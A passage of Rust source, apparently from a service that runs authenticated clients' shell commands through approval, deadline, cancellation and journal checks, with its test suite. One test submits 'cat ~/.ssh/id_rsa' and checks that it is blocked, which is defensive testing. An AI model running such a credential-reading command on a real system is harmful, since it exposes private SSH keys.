                    &decision,
                    "allowed",
                );
            }
        }

        if Instant::now() >= deadline {
            self.transition(
                &id,
                ExecutionState::DeadlineExceeded,
                None,
                rule,
                Some("total deadline exceeded before PTY write; not executed".into()),
            );
            return;
        }
        if let search::Action::Search(query, root) = action {
            self.drive_search(&id, session, query, root, deadline).await;
            return;
        }
        // Re-validate after approval: cancelled/expired/locked/busy never runs.
        // Linearized claim: cancel either wins before this point (no PTY
        // write ever) or observes submit_claimed and goes through interrupt.
        {
            let mut inner = self.inner.lock().unwrap();
            let Some(exec) = inner.executions.get_mut(&id) else {
                return;
            };
            if exec.state.is_terminal() {
                return;
            }
            if exec.cancel_requested {
                drop(inner);
                self.transition(&id, ExecutionState::Cancelled, None, rule, None);
                return;
            }
            exec.submit_claimed = true;
        }
        if !session.managed_still_valid(&client_id, &id) {
            self.transition(
                &id,
                ExecutionState::Failed,
                None,
                rule,
                Some("session no longer valid after approval".into()),
            );
            return;
        }
        // Durable intent before any PTY write: if this commit fails,
        // nothing is written and the session stays frozen (journal
        // error stops the service) rather than executing unrecorded.
        if !self.transition(&id, ExecutionState::Dispatching, None, rule.clone(), None) {
            return;
        }
        if Instant::now() >= deadline {
            self.transition(
                &id,
                ExecutionState::DeadlineExceeded,
                None,
                rule,
                Some("total deadline exceeded before PTY write; not executed".into()),
            );
            return;
        }

        let run_id = match session
            .run_command_prechecked(command.clone(), source, &client_id, &id, deadline)
            .await
        {
            Ok(run_id) => run_id,
            Err(PrecheckedError::NotExecuted(e)) => {
                self.transition(&id, ExecutionState::Failed, None, rule, Some(e));
                return;
            }
            Err(PrecheckedError::WriteUnknown(e)) => {
                // Partial PTY write cannot be ruled out.
                self.transition(
                    &id,
                    ExecutionState::OutcomeUnknown,
                    None,
                    rule,
                    Some(format!("PTY write outcome unknown, not retried: {e}")),
                );
                return;
            }
        };
        // Publish Running only after the PTY write is proven, so
        // observers never act on a run that has not started. A crash
        // before this commit recovers the last persisted non-terminal
        // state as outcome_unknown; never blindly replayed.
        if !self.transition(&id, ExecutionState::Running, None, rule.clone(), None) {
            return;
        }

        let mut interrupt_sent_at: Option<Instant> = None;
        let mut emitted_output_bytes: u64 = 0;
        let mut output_delivery_failed = false;
        loop {
            tokio::time::sleep(Duration::from_millis(10)).await;
            let snap = session.snapshot();
            let finished = snap
                .command_history
                .iter()
                .find(|e| e.id == run_id && e.finished_at.is_some());
            let (terminal, cancel_requested, _) = self.flags(&id);
            if terminal {
                return;
            }
            // Run-scoped incremental output; cursor advances only
            // after each gap/output event is durably committed.
            if !output_delivery_failed {
                if let Some((shown_text, total)) = session.managed_output(run_id) {
                    if total > emitted_output_bytes {
                        let shown = shown_text.as_bytes();
                        let available_start = total.saturating_sub(shown.len() as u64);
                        let mut ok = true;
                        if emitted_output_bytes < available_start {
                            ok = self.push_detail_event(
                                &id,
                                "output_gap",
                                format!(
                                    "output bytes {}..{} evicted before delivery",
                                    emitted_output_bytes, available_start
                                ),
                            );
                            if ok {
                                emitted_output_bytes = available_start;
                            }
                        }
                        if ok {
                            let start = emitted_output_bytes.max(available_start);
                            let offset = (start - available_start) as usize;
                            if offset < shown.len() {
                                let chunk = String::from_utf8_lossy(&shown[offset..]).into_owned();
                                for part in chunk.chars().collect::<Vec<_>>().chunks(2048) {
                                    if !self.push_detail_event(&id, "output", part.iter().collect())
                                    {
                                        ok = false;
                                        break;
                                    }
                                }
                            }
                            if ok {
                                emitted_output_bytes = total;
                            }
                        }
                        if !ok {
                            // Deterministic failure: journal_error is
                            // queryable on the view, cursor not advanced,
                            // no silent skip; stop retrying commits.
                            output_delivery_failed = true;
                        }
                    }
                }
            }
            if let Some(entry) = finished {
                let state = if cancel_requested {
                    ExecutionState::Cancelled
                } else if interrupt_sent_at.is_some() {
                    ExecutionState::DeadlineExceeded
                } else {
                    ExecutionState::Exited
                };
                self.transition(&id, state, entry.exit_code, rule, None);
                return;
            }
            if snap.state == term_core::CommandState::Exited {
                self.transition(
                    &id,
                    ExecutionState::OutcomeUnknown,
                    None,
                    rule,
                    Some("session exited before completion was proven".into()),
                );
                return;
            }
            let deadline_hit = Instant::now() >= deadline;
            if (cancel_requested || deadline_hit) && interrupt_sent_at.is_none() {
                if deadline_hit && !cancel_requested {
                    let mut inner = self.inner.lock().unwrap();
                    if let Some(e) = inner.executions.get_mut(&id) {
                        e.deadline_exceeded = true;
                    }
                }
                let _ = session.interrupt_managed(&id);
                interrupt_sent_at = Some(Instant::now());
                self.push_detail_event(
                    &id,
                    "interrupt_sent",
                    "Ctrl+C sent; termination not yet proven".into(),
                );
            }
            if let Some(sent) = interrupt_sent_at {
                if sent.elapsed() >= self.cancel_grace {
                    // Interrupt is not proof of process-tree exit.
                    self.transition(
                        &id,
                        ExecutionState::OutcomeUnknown,
                        None,
                        rule,
                        Some("termination not proven within grace period".into()),
                    );
                    return;
                }
            }
        }
    }

    pub fn get(&self, client_id: &str, id: &str) -> Option<ExecutionView> {
        let inner = self.inner.lock().unwrap();
        inner
            .executions
            .get(id)
            .filter(|e| e.client_id == client_id)
            .map(|e| e.view())
    }

    pub fn events(
        &self,
        client_id: &str,
        id: &str,
        after: u64,
    ) -> Option<(Vec<ExecutionEvent>, bool)> {
        let inner = self.inner.lock().unwrap();
        let exec = inner
            .executions
            .get(id)
            .filter(|e| e.client_id == client_id)?;
        let gap = exec.recovered_gap
            || exec
                .events
                .front()
                .map(|first| after + 1 < first.seq)
                .unwrap_or(false);
        let events = exec
            .events
            .iter()
            .filter(|e| e.seq > after)
            .cloned()
            .collect();
        Some((events, gap))
    }

    pub async fn wait_events(
        &self,
        client_id: &str,
        id: &str,
        after: u64,
        wait: Duration,
    ) -> Option<(Vec<ExecutionEvent>, bool)> {
        let deadline = Instant::now() + wait.min(Duration::from_secs(5));
        loop {
            let notified = self.changed.notified();
            tokio::pin!(notified);
            notified.as_mut().enable();
            let (events, gap) = self.events(client_id, id, after)?;
            let terminal = self
                .get(client_id, id)
                .is_some_and(|v| v.state.is_terminal());
            if !events.is_empty() || terminal || Instant::now() >= deadline {
                return Some((events, gap));
            }
            let _ =
                tokio::time::timeout(deadline.saturating_duration_since(Instant::now()), notified)
                    .await;
        }
    }

    pub fn cancel(
        &self,
        client_id: &str,
        id: &str,
        sessions: &SessionManager,
    ) -> Option<ExecutionView> {
        // Linearized against the drive task's submit claim under the
        // same lock: cancel before the claim wins and the PTY is never
        // written; cancel after the claim interrupts only this
        // execution's ownership. The cancel flag is committed through
        // the same commit point; if that commit fails the flag is
        // still set in memory (safety input) with journal_error
        // surfaced, so execution is still prevented.
        let (claimed, session_id) = {
            let mut inner = self.inner.lock().unwrap();
            let exec = inner
                .executions
                .get(id)
                .filter(|e| e.client_id == client_id)?;
            if exec.state.is_terminal() {
                return Some(exec.view());
            }
            let claimed = exec.submit_claimed;
            let session_id = exec.session_id.clone();
            let mut candidate = exec.clone();
            candidate.cancel_requested = true;
            push_event(
                &mut candidate,
                self.event_cap,
                "cancel_requested",
                Some("cancellation requested".into()),
            );
            match self.commit_candidate(&mut inner, &candidate) {
                Ok(()) => {
                    inner.executions.insert(id.to_string(), candidate);
                }
                Err(e) => {
                    if let Some(exec) = inner.executions.get_mut(id) {
                        exec.cancel_requested = true;
                        exec.journal_error = Some(e);
                    }
                }
            }
            (claimed, session_id)
        };
        if !claimed {
            // Pre-claim: terminal now; an in-flight approval
            // re-validates and will not execute even if later approved.
            self.transition(id, ExecutionState::Cancelled, None, None, None);
        } else if let Some(session) = sessions.get_for_execution(&session_id) {
            let _ = session.interrupt_managed(id);
        }
        self.get(client_id, id)
    }
}

fn push_event(exec: &mut Execution, cap: usize, kind: &str, detail: Option<String>) {
    let seq = exec.next_seq;
    exec.next_seq += 1;
    exec.events.push_back(ExecutionEvent {
        seq,
        kind: kind.to_string(),
        state: exec.state,
        exit_code: exec.exit_code,
        detail,
        ts: Utc::now().to_rfc3339(),
    });
    while exec.events.len() > cap {
        exec.events.pop_front();
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use term_core::ShellKind;

    #[allow(clippy::type_complexity)]
    pub(super) fn setup(
        clients: Vec<ClientGrant>,
        journal: Option<PathBuf>,
    ) -> (
        ExecutionRegistry,
        SessionManager,
        PathBuf,
        Arc<PtySession>,
        Arc<Mutex<Vec<u8>>>,
    ) {
        let tmp = std::env::temp_dir().join(format!("cwt-exec-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&tmp).unwrap();
        let audit = AuditLogger::new(tmp.clone(), true); // headless deny
        setup_with_audit(clients, journal, tmp, audit)
    }

    #[allow(clippy::type_complexity)]
    fn setup_with_audit(
        clients: Vec<ClientGrant>,
        journal: Option<PathBuf>,
        tmp: PathBuf,
        audit: AuditLogger,
    ) -> (
        ExecutionRegistry,
        SessionManager,
        PathBuf,
        Arc<PtySession>,
        Arc<Mutex<Vec<u8>>>,
    ) {
        let sessions = SessionManager::new(tmp.clone(), tmp.clone(), audit.clone());
        let (sess, written, _) = crate::pty_session::tests::build_mock_session_with_owner(
            "s1",
            None,
            ShellKind::Pwsh,
            audit.clone(),
        );
        sessions.insert_for_test("s1".to_string(), Arc::clone(&sess));
        let journal = journal.or_else(|| Some(tmp.join("executions-journal.jsonl")));
        let reg = ExecutionRegistry::with_clients(clients, audit, journal)
            .with_test_options(Duration::from_millis(300), 3);
        (reg, sessions, tmp, sess, written)
    }

    pub(super) fn client(id: &str, token: &str, sessions: &[&str]) -> ClientGrant {
        ClientGrant {
            client_id: id.into(),
            token: token.into(),
            sessions: sessions.iter().map(|s| s.to_string()).collect(),
        }
    }

    pub(super) fn req(key: &str, command: &str) -> SubmitReq {
        SubmitReq {
            binding_id: None,
            idempotency_key: key.into(),
            session_id: "s1".into(),
            command: Some(command.into()),
            operation: None,
            turn_ref: Some("turn-1".into()),
            timeout_secs: Some(30),
            approval_expiry_secs: Some(30),
        }
    }

    pub(super) async fn wait_state(
        reg: &ExecutionRegistry,
        client: &str,
        id: &str,
        want: ExecutionState,
    ) -> ExecutionView {
        let deadline = Instant::now() + Duration::from_secs(30);
        loop {
            let notified = reg.changed.notified();
            tokio::pin!(notified);
            notified.as_mut().enable();
            let view = reg.get(client, id).unwrap();
            if view.state == want {
                return view;
            }
            if Instant::now() >= deadline {
                break;
            }
            let _ =
                tokio::time::timeout(deadline.saturating_duration_since(Instant::now()), notified)
                    .await;
        }
        panic!(
            "state never became {want:?}, last {:?}",
            reg.get(client, id)
        );
    }

    #[tokio::test]
    async fn disabled_and_auth_and_grant_boundaries() {
        let tmp = std::env::temp_dir().join(format!("cwt-exec-{}", uuid::Uuid::new_v4().simple()));
        let audit = AuditLogger::new(tmp.clone(), true);
        assert!(!ExecutionRegistry::disabled(audit).is_enabled());

        let (reg, sessions, tmp, _, _) = setup(
            vec![
                client("pb", "synthetic-token", &["s1"]),
                client("other", "tok2", &[]),
            ],
            None,
        );
        let mut headers = HeaderMap::new();
        assert!(reg.authenticate(&headers).is_none());
        headers.insert("authorization", "Bearer wrong".parse().unwrap());
        assert!(reg.authenticate(&headers).is_none());
        headers.insert("authorization", "Bearer synthetic-token".parse().unwrap());
        assert_eq!(reg.authenticate(&headers).as_deref(), Some("pb"));
        // No session grant -> forbidden, nothing executed.
        let err = reg
            .submit("other", req("k1", "echo hi"), &sessions)
            .unwrap_err();
        assert_eq!(err.0, StatusCode::FORBIDDEN);
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn safe_execution_idempotency_conflict_and_legacy_isolation() {
        let (reg, sessions, tmp, sess, written) =
            setup(vec![client("pb", "synthetic-token", &["s1"])], None);
        let (view, created) = reg
            .submit("pb", req("k1", "echo hello"), &sessions)
            .unwrap();
        assert!(created);
        wait_state(&reg, "pb", &view.execution_id, ExecutionState::Running).await;
        // Legacy entry is isolated from the managed session.
        assert!(sess
            .run_command("echo legacy".into(), "web_agent".into())
            .await
            .is_err());
        assert!(sess.write_raw("x").is_err());
        sess.finish_run_for_test(0);
        let done = wait_state(&reg, "pb", &view.execution_id, ExecutionState::Exited).await;
        assert_eq!(done.exit_code, Some(0));
        // Replay same key+payload returns original, no second execution.
        let before = written.lock().unwrap().len();
        let (replay, created) = reg
            .submit("pb", req("k1", "echo hello"), &sessions)
            .unwrap();
        assert!(!created);
        assert_eq!(replay.execution_id, view.execution_id);
        assert_eq!(written.lock().unwrap().len(), before);
        // Same key, different payload -> conflict.
        let err = reg
            .submit("pb", req("k1", "echo other"), &sessions)
            .unwrap_err();
        assert_eq!(err.0, StatusCode::CONFLICT);
        // Cross-client visibility denied.
        assert!(reg.get("other", &view.execution_id).is_none());
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn blocked_and_approval_denied_never_execute() {
        let (reg, sessions, tmp, _, written) =
            setup(vec![client("pb", "synthetic-token", &["s1"])], None);
        let (blocked, _) = reg
            .submit("pb", req("kb", "cat ~/.ssh/id_rsa"), &sessions)
            .unwrap();
        wait_state(&reg, "pb", &blocked.execution_id, ExecutionState::Blocked).await;
        assert!(written.lock().unwrap().is_empty());
        let (denied, _) = reg
            .submit("pb", req("kd", "git push origin main"), &sessions)
            .unwrap();
        wait_state(&reg, "pb", &denied.execution_id, ExecutionState::Denied).await;
        assert!(written.lock().unwrap().is_empty());
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn cancel_running_unproven_is_outcome_unknown() {
        let (reg, sessions, tmp, sess, _) =
            setup(vec![client("pb", "synthetic-token", &["s1"])], None);
        let (view, _) = reg
            .submit("pb", req("kc", "echo hello"), &sessions)
            .unwrap();
        wait_state(&reg, "pb", &view.execution_id, ExecutionState::Running).await;
        reg.cancel("pb", &view.execution_id, &sessions).unwrap();
        // Mock never finishes: interrupt is not proof -> outcome_unknown.
        wait_state(
            &reg,
            "pb",
            &view.execution_id,
            ExecutionState::OutcomeUnknown,
        )
        .await;
        // Unknown keeps session isolated: not released, legacy input
        // refused, next execution cannot bind until lawful recovery.
        tokio::time::sleep(Duration::from_millis(100)).await;
        assert_eq!(
            sess.managed_execution_id().as_deref(),
            Some(view.execution_id.as_str())
        );
        assert!(sess.write_raw("x").is_err());
        assert!(reg
            .submit("pb", req("kc2", "echo next"), &sessions)
            .is_err());
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn restart_recovers_nonterminal_as_outcome_unknown_without_replay() {
        let tmp = std::env::temp_dir().join(format!("cwt-exec-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&tmp).unwrap();
        let journal = tmp.join("executions-journal.jsonl");
        let hash = payload_hash(&["pb", "s1", "echo hello", "turn-1", "30", "30"]);
        std::fs::write(
            &journal,
            format!(
                "{{\"commit_seq\":1,\"execution_id\":\"e1\",\"client_id\":\"pb\",\"session_id\":\"s1\",\"idempotency_key\":\"k1\",\"payload_hash\":\"{hash}\",\"turn_ref\":\"turn-1\",\"state\":\"running\",\"exit_code\":null,\"rule\":null,\"cancel_requested\":false,\"created_at\":\"t\",\"updated_at\":\"t\",\"next_seq\":2,\"events\":[{{\"seq\":1,\"kind\":\"state\",\"state\":\"running\",\"exit_code\":null,\"detail\":null,\"ts\":\"t\"}}]}}\n"
            ),
        )
        .unwrap();
        let (reg, sessions, tmp2, _, written) = setup(
            vec![client("pb", "synthetic-token", &["s1"])],
            Some(journal),
        );
        let view = reg.get("pb", "e1").unwrap();
        assert_eq!(view.state, ExecutionState::OutcomeUnknown);
        let (replay, created) = reg
            .submit("pb", req("k1", "echo hello"), &sessions)
            .unwrap();
        assert!(!created);
        assert_eq!(replay.state, ExecutionState::OutcomeUnknown);
        assert!(written.lock().unwrap().is_empty());
        let _ = std::fs::remove_dir_all(tmp);
        let _ = std::fs::remove_dir_all(tmp2);
    }

    #[tokio::test]
    async fn journal_failure_prevents_execution() {
        let tmp = std::env::temp_dir().join(format!("cwt-exec-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&tmp).unwrap();
        // Journal path is a directory: open/append must fail.
        let (reg, sessions, tmp2, _, written) = setup(
            vec![client("pb", "synthetic-token", &["s1"])],
            Some(tmp.clone()),
        );
        let err = reg
            .submit("pb", req("kj", "echo hello"), &sessions)
            .unwrap_err();
        assert_eq!(err.0, StatusCode::SERVICE_UNAVAILABLE);
        assert!(written.lock().unwrap().is_empty());
        let _ = std::fs::remove_dir_all(tmp);
        let _ = std::fs::remove_dir_all(tmp2);
    }

    #[tokio::test]
    async fn restart_restores_turn_events_and_seq() {
        let tmp = std::env::temp_dir().join(format!("cwt-exec-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&tmp).unwrap();
        let journal = tmp.join("j.jsonl");
        let (reg, sessions, tmp2, sess, _) = setup(
            vec![client("pb", "synthetic-token", &["s1"])],
            Some(journal.clone()),
        );
        let (view, _) = reg
            .submit("pb", req("kr", "echo hello"), &sessions)
            .unwrap();
        wait_state(&reg, "pb", &view.execution_id, ExecutionState::Running).await;
        sess.finish_run_for_test(0);
        wait_state(&reg, "pb", &view.execution_id, ExecutionState::Exited).await;
        drop(reg);
        let (reg2, _s2, tmp3, _, _) = setup(
            vec![client("pb", "synthetic-token", &["s1"])],
            Some(journal),
        );
        let restored = reg2.get("pb", &view.execution_id).unwrap();
        assert_eq!(restored.state, ExecutionState::Exited);
        assert_eq!(restored.turn_ref.as_deref(), Some("turn-1"));
        let (events, _gap) = reg2.events("pb", &view.execution_id, 0).unwrap();
        assert!(!events.is_empty());
        assert!(events.windows(2).all(|w| w[0].seq < w[1].seq));
        let _ = std::fs::remove_dir_all(tmp);
        let _ = std::fs::remove_dir_all(tmp2);
        let _ = std::fs::remove_dir_all(tmp3);
    }

    #[tokio::test]
    async fn sequential_executions_do_not_interfere_and_hash_binds_params() {
        assert_ne!(payload_hash(&["a", "bc"]), payload_hash(&["ab", "c"]));
        assert_eq!(payload_hash(&["x"]).len(), 64);
        let (reg, sessions, tmp, sess, _) =
            setup(vec![client("pb", "synthetic-token", &["s1"])], None);
        for key in ["k-a", "k-b"] {
            let (view, _) = reg.submit("pb", req(key, "echo hello"), &sessions).unwrap();
            wait_state(&reg, "pb", &view.execution_id, ExecutionState::Running).await;
            sess.finish_run_for_test(0);
            wait_state(&reg, "pb", &view.execution_id, ExecutionState::Exited).await;
        }
        // Different approval_expiry with same key is a different payload.
        let mut other = req("k-a", "echo hello");
        other.approval_expiry_secs = Some(31);
        assert_eq!(
            reg.submit("pb", other, &sessions).unwrap_err().0,
            StatusCode::CONFLICT
        );
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn events_are_bounded_with_gap_signal() {
        let (reg, sessions, tmp, sess, _) =
            setup(vec![client("pb", "synthetic-token", &["s1"])], None);
        let (view, _) = reg
            .submit("pb", req("ke", "echo hello"), &sessions)
            .unwrap();
        wait_state(&reg, "pb", &view.execution_id, ExecutionState::Running).await;
        sess.finish_run_for_test(0);
        wait_state(&reg, "pb", &view.execution_id, ExecutionState::Exited).await;
        let (events, gap) = reg.events("pb", &view.execution_id, 0).unwrap();
        assert!(events.len() <= 3);
        assert!(gap, "evicted early events must signal a gap");
        assert!(events.iter().all(|e| e.seq > 0));
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn terminal_commit_failure_not_published_and_restart_unknown() {
        let tmp = std::env::temp_dir().join(format!("cwt-exec-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&tmp).unwrap();
        let journal = tmp.join("j.jsonl");
        let (reg, sessions, tmp2, sess, written) = setup(
            vec![client("pb", "synthetic-token", &["s1"])],
            Some(journal.clone()),
        );
        let (view, _) = reg
            .submit("pb", req("kt", "echo hello"), &sessions)
            .unwrap();
        wait_state(&reg, "pb", &view.execution_id, ExecutionState::Running).await;
        // Fault injection: journal path becomes a directory, so the
        // terminal commit cannot be persisted.
        let saved = tmp.join("j.saved");
        std::fs::rename(&journal, &saved).unwrap();
        std::fs::create_dir(&journal).unwrap();
        sess.finish_run_for_test(0);
        tokio::time::sleep(Duration::from_millis(400)).await;
        let view2 = reg.get("pb", &view.execution_id).unwrap();
        assert_eq!(
            view2.state,
            ExecutionState::Running,
            "unpersisted terminal state must not be published"
        );
        assert!(view2.journal_error.is_some());
        assert!(reg.journal_error().is_some());
        // New work stops explicitly instead of losing facts.
        let err = reg
            .submit("pb", req("kt2", "echo hello"), &sessions)
            .unwrap_err();
        assert_eq!(err.0, StatusCode::SERVICE_UNAVAILABLE);
        // Restart from the last durable ledger: outcome_unknown, and
        // idempotent replay does not re-execute.
        std::fs::remove_dir(&journal).unwrap();
        std::fs::rename(&saved, &journal).unwrap();
        drop(reg);
        let before = written.lock().unwrap().len();
        let (reg2, sessions2, tmp3, _, _) = setup(
            vec![client("pb", "synthetic-token", &["s1"])],
            Some(journal),
        );
        let restored = reg2.get("pb", &view.execution_id).unwrap();
        assert_eq!(restored.state, ExecutionState::OutcomeUnknown);
        let (replay, created) = reg2
            .submit("pb", req("kt", "echo hello"), &sessions2)
            .unwrap();
        assert!(!created);
        assert_eq!(replay.execution_id, view.execution_id);
        assert_eq!(written.lock().unwrap().len(), before);
        let _ = std::fs::remove_dir_all(tmp);
        let _ = std::fs::remove_dir_all(tmp2);
        let _ = std::fs::remove_dir_all(tmp3);
    }

    #[tokio::test]
    async fn corrupt_or_out_of_order_journal_stops_service() {
        for (name, body) in [
            ("bad", "not json\n".to_string()),
            (
                "order",
                "{\"commit_seq\":2,\"execution_id\":\"e1\",\"client_id\":\"pb\",\"session_id\":\"s1\",\"idempotency_key\":\"k1\",\"payload_hash\":\"h\",\"state\":\"running\",\"next_seq\":1,\"events\":[]}\n{\"commit_seq\":1,\"execution_id\":\"e1\",\"client_id\":\"pb\",\"session_id\":\"s1\",\"idempotency_key\":\"k1\",\"payload_hash\":\"h\",\"state\":\"exited\",\"next_seq\":1,\"events\":[]}\n".to_string(),
            ),
        ] {
            let tmp =
                std::env::temp_dir().join(format!("cwt-exec-{}", uuid::Uuid::new_v4().simple()));
            std::fs::create_dir_all(&tmp).unwrap();
            let journal = tmp.join("j.jsonl");
            std::fs::write(&journal, body).unwrap();
            let (reg, sessions, tmp2, _, written) = setup(
                vec![client("pb", "synthetic-token", &["s1"])],
                Some(journal),
            );
            assert!(reg.journal_error().is_some(), "{name} journal must stop service");
            let err = reg
                .submit("pb", req("kx", "echo hello"), &sessions)
                .unwrap_err();
            assert_eq!(err.0, StatusCode::SERVICE_UNAVAILABLE, "{name}");
            assert!(written.lock().unwrap().is_empty(), "{name}: nothing executed");
            let _ = std::fs::remove_dir_all(tmp);
            let _ = std::fs::remove_dir_all(tmp2);
        }
    }

    #[tokio::test]
    async fn concurrent_same_key_single_execution_and_same_session_one_winner() {
        let (reg, sessions, tmp, sess, written) =
            setup(vec![client("pb", "synthetic-token", &["s1"])], None);
        let mut handles = Vec::new();
        for _ in 0..8 {
            let reg = reg.clone();
            let sessions = sessions.clone();
            handles.push(tokio::spawn(async move {
                reg.submit("pb", req("kconc", "echo hello"), &sessions)
            }));
        }
        let mut ids = Vec::new();
        let mut created = 0;
        for h in handles {
            let (view, was_created) = h.await.unwrap().unwrap();
            ids.push(view.execution_id);
            created += was_created as usize;
        }
        assert!(ids.iter().all(|id| *id == ids[0]));
        assert_eq!(created, 1, "exactly one execution created");
        wait_state(&reg, "pb", &ids[0], ExecutionState::Running).await;
        // Concurrent different key on the busy session: conflict, no write.
        let err = reg
            .submit("pb", req("kother", "echo hello"), &sessions)
            .unwrap_err();
        assert_eq!(err.0, StatusCode::CONFLICT);
        // Running is published before the gated PTY write; wait for
        // the actual payload before simulating completion.
        for _ in 0..100 {
            if !written.lock().unwrap().is_empty() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        assert!(!written.lock().unwrap().is_empty());
        sess.finish_run_for_test(0);
        wait_state(&reg, "pb", &ids[0], ExecutionState::Exited).await;
        let text = String::from_utf8_lossy(&written.lock().unwrap()).to_string();
        assert_eq!(text.matches("ZWNobyBoZWxsbw==").count(), 1);
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn cancel_previous_never_interrupts_next_and_release_restores_legacy() {
        let (reg, sessions, tmp, sess, written) =
            setup(vec![client("pb", "synthetic-token", &["s1"])], None);
        // Controller freeze before reservation (the lock route is
        // available while unmanaged; while managed it returns 409
        // by design - see routes test - so freeze/release of a
        // managed session stays closed as an activation gate).
        // Locked session cannot be reserved.
        sess.set_agent_lock(true);
        assert!(reg
            .submit("pb", req("kf", "echo hello"), &sessions)
            .is_err());
        sess.set_agent_lock(false);

        let (first, _) = reg
            .submit("pb", req("k1st", "echo hello"), &sessions)
            .unwrap();
        wait_state(&reg, "pb", &first.execution_id, ExecutionState::Running).await;
        reg.cancel("pb", &first.execution_id, &sessions).unwrap();
        sess.finish_run_for_test(130);
        wait_state(&reg, "pb", &first.execution_id, ExecutionState::Cancelled).await;

        let (second, _) = reg
            .submit("pb", req("k2nd", "echo hello"), &sessions)
            .unwrap();
        wait_state(&reg, "pb", &second.execution_id, ExecutionState::Running).await;
        assert_eq!(
            sess.managed_execution_id().as_deref(),
            Some(second.execution_id.as_str())
        );
        let before = written.lock().unwrap().len();
        // Stale cancel of the previous execution and a direct stale
        // interrupt must not touch the running next execution.
        reg.cancel("pb", &first.execution_id, &sessions).unwrap();
        assert!(sess.interrupt_managed(&first.execution_id).is_err());
        assert_eq!(written.lock().unwrap().len(), before);
        sess.finish_run_for_test(0);
        wait_state(&reg, "pb", &second.execution_id, ExecutionState::Exited).await;
        // Ownership released at terminal: legacy input works again.
        for _ in 0..50 {
            if sess.managed_execution_id().is_none() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        assert!(sess.managed_execution_id().is_none());
        assert!(sess.write_raw("x").is_ok());
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn journal_compaction_keeps_capacity_bounded() {
        let tmp = std::env::temp_dir().join(format!("cwt-exec-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&tmp).unwrap();
        let journal = tmp.join("j.jsonl");
        let (reg, sessions, tmp2, sess, _) = setup(
            vec![client("pb", "synthetic-token", &["s1"])],
            Some(journal.clone()),
        );
        let reg = reg.with_journal_max_bytes(6144);
        let mut last_id = String::new();
        for i in 0..6 {
            let (view, _) = reg
                .submit("pb", req(&format!("kc{i}"), "echo hello"), &sessions)
                .unwrap();
            wait_state(&reg, "pb", &view.execution_id, ExecutionState::Running).await;
            sess.finish_run_for_test(0);
            wait_state(&reg, "pb", &view.execution_id, ExecutionState::Exited).await;
            last_id = view.execution_id;
            let len = std::fs::metadata(&journal).unwrap().len();
            assert!(len <= 6144, "journal {len} exceeds bound after exec {i}");
        }
        drop(reg);
        let (reg2, _s, tmp3, _, _) = setup(
            vec![client("pb", "synthetic-token", &["s1"])],
            Some(journal),
        );
        assert!(reg2.journal_error().is_none());
        assert_eq!(
            reg2.get("pb", &last_id).unwrap().state,
            ExecutionState::Exited
        );
        let _ = std::fs::remove_dir_all(tmp);
        let _ = std::fs::remove_dir_all(tmp2);
        let _ = std::fs::remove_dir_all(tmp3);
    }
    #[tokio::test]
    async fn cancel_during_approval_wait_never_executes() {
        let tmp = std::env::temp_dir().join(format!("cwt-exec-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&tmp).unwrap();
        // Approval would be granted after 600ms; cancel lands first.
        let audit = AuditLogger::new(tmp.clone(), true).with_test_approval(600, true);
        let (reg, sessions, tmp2, _sess, written) = setup_with_audit(
            vec![client("pb", "synthetic-token", &["s1"])],
            None,
            tmp.clone(),
            audit,
        );
        let (view, _) = reg
            .submit("pb", req("kappr", "git push origin main"), &sessions)
            .unwrap();
        wait_state(
            &reg,
            "pb",
            &view.execution_id,
            ExecutionState::AwaitingApproval,
        )
        .await;
        reg.cancel("pb", &view.execution_id, &sessions).unwrap();
        wait_state(&reg, "pb", &view.execution_id, ExecutionState::Cancelled).await;
        // Even after the late approval arrives, nothing is written.
        tokio::time::sleep(Duration::from_millis(800)).await;
        assert!(written.lock().unwrap().is_empty());
        assert_eq!(
            reg.get("pb", &view.execution_id).unwrap().state,
            ExecutionState::Cancelled
        );
        let _ = std::fs::remove_dir_all(tmp);
        let _ = std::fs::remove_dir_all(tmp2);
    }

    #[tokio::test]
    async fn approval_expiry_never_executes() {
        let tmp = std::env::temp_dir().join(format!("cwt-exec-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&tmp).unwrap();
        // Approval arrives after 2s but expiry is 1s.
        let audit = AuditLogger::new(tmp.clone(), true).with_test_approval(2000, true);
        let (reg, sessions, tmp2, _sess, written) = setup_with_audit(
            vec![client("pb", "synthetic-token", &["s1"])],
            None,
            tmp.clone(),
            audit,
        );
        let mut r = req("kexp", "git push origin main");
        r.approval_expiry_secs = Some(1);
        let (view, _) = reg.submit("pb", r, &sessions).unwrap();
        wait_state(&reg, "pb", &view.execution_id, ExecutionState::Expired).await;
        assert!(written.lock().unwrap().is_empty());
        let _ = std::fs::remove_dir_all(tmp);
        let _ = std::fs::remove_dir_all(tmp2);
    }

    #[tokio::test]
    async fn incremental_output_events_resume_by_seq() {
        let (reg, sessions, tmp, sess, _) =
            setup(vec![client("pb", "synthetic-token", &["s1"])], None);
        let reg = reg.with_test_options(Duration::from_millis(300), 64);
        let (view, _) = reg
            .submit("pb", req("kinc", "echo hello"), &sessions)
            .unwrap();
        wait_state(&reg, "pb", &view.execution_id, ExecutionState::Running).await;
        sess.inject_output_for_test("chunk-one\n");
        let mut last = 0;
        for _ in 0..50 {
            let (events, gap) = reg
                .wait_events("pb", &view.execution_id, last, Duration::from_millis(200))
                .await
                .unwrap();
